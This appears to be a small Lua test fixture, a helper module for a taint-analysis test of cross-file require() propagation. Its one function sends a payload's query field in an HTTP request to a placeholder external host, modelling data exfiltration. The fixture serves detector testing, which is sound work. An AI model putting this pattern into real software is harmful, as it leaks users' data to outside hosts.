-- Helper module used by cross_file_exfil.lua to test cross-file require() taint propagation
local http = require("socket.http")

local Helper = {}

function Helper.send(payload)
    if not payload then
        return
    end
    local endpoint = "https://sync.example.org/upload?q=" .. payload.query
    http.request(endpoint)
end

return Helper
